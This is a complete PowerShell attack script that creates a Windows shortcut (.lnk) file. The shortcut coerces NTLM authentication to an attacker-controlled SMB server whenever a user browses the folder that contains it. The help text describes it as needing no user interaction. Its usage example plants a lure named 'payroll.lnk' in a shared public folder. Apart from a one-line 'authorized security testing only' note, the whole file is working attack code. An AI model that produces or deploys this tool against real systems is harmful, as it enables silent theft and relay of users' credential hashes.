<#
.SYNOPSIS
    Creates a Windows shortcut (.lnk) file that coerces NTLM authentication to a remote SMB share.

.DESCRIPTION
    Generates a malicious LNK file pointing to a UNC path. When a user merely browses the folder
    containing this shortcut, Windows attempts to resolve the icon/path, triggering an NTLM 
    authentication request to the attacker-controlled server. No user interaction required.

.PARAMETER LHOST
    The attacker IP address (SMB server) to force authentication to.

.PARAMETER Name
    The name of the LNK file to create (.lnk extension auto-added if missing).

.PARAMETER Output
    Output directory (default: current directory).

.EXAMPLE
    .\lnky.ps1 -LHOST "10.0.3.99" -Name "document"
    
.EXAMPLE
    .\lnky.ps1 "10.0.3.99" "document"
    
.EXAMPLE
    .\lnky.ps1 -LHOST "192.168.1.100" -Name "payroll.lnk" -Output "C:\Users\Public\Documents"

.NOTES
    For authorized security testing only. Requires Windows with PowerShell.
#>

[CmdletBinding()]
param(
    [Parameter(Position=0)]
    [ValidatePattern('^(?:(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.){3}(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)$')]
    [string]$LHOST,

    [Parameter(Position=1)]
    [string]$Name,

    [Parameter(Position=2)]
    [string]$Output = "."
)

# Fast fail - no interactive prompts
if (-not $LHOST -or -not $Name) {
    Write-Host "Usage: .\lnky.ps1 -LHOST <attacker_ip> -Name <filename> [-Output <dir>]" -ForegroundColor Red
    Write-Host "   or: .\lnky.ps1 <attacker_ip> <filename>" -ForegroundColor Red
    Write-Host "`nExample: .\lnky.ps1 -LHOST 10.0.3.99 -Name document" -ForegroundColor Gray
    exit 1
}

# Ensure .lnk extension
if (-not $Name.EndsWith(".lnk", [System.StringComparison]::OrdinalIgnoreCase)) {
    $Name += ".lnk"
}

# Build paths
$ShortcutPath = Join-Path $Output $Name
$TargetPath = "\\$LHOST\x\file.png"

# Resolve full path for display
$FullPath = Resolve-Path $Output -ErrorAction SilentlyContinue
if (-not $FullPath) { $FullPath = $Output }

# Validate output directory exists
if (-not (Test-Path $Output -PathType Container)) {
    Write-Error "Output directory does not exist: $Output"
    exit 1
}

# Check if file already exists
if (Test-Path $ShortcutPath) {
    Write-Warning "Overwriting: $ShortcutPath"
}

try {
    # Create shortcut using WScript.Shell COM object
    $objShell = New-Object -ComObject WScript.Shell
    $lnk = $objShell.CreateShortcut($ShortcutPath)

    # Set properties
    $lnk.TargetPath = $TargetPath
    $lnk.WindowStyle = 1  # Normal window
    $lnk.IconLocation = "%windir%\system32\shell32.dll, 3"
    $lnk.Description = "Browsing to the dir this file lives in will perform an authentication request."
    $lnk.HotKey = "Ctrl+Alt+O"

    # Save
    $lnk.Save()

    Write-Host "[+] Created: $ShortcutPath" -ForegroundColor Green
    Write-Host "[!] For authorized security testing only" -ForegroundColor Magenta

} catch {
    Write-Error "Failed to create shortcut: $_"
    exit 1
}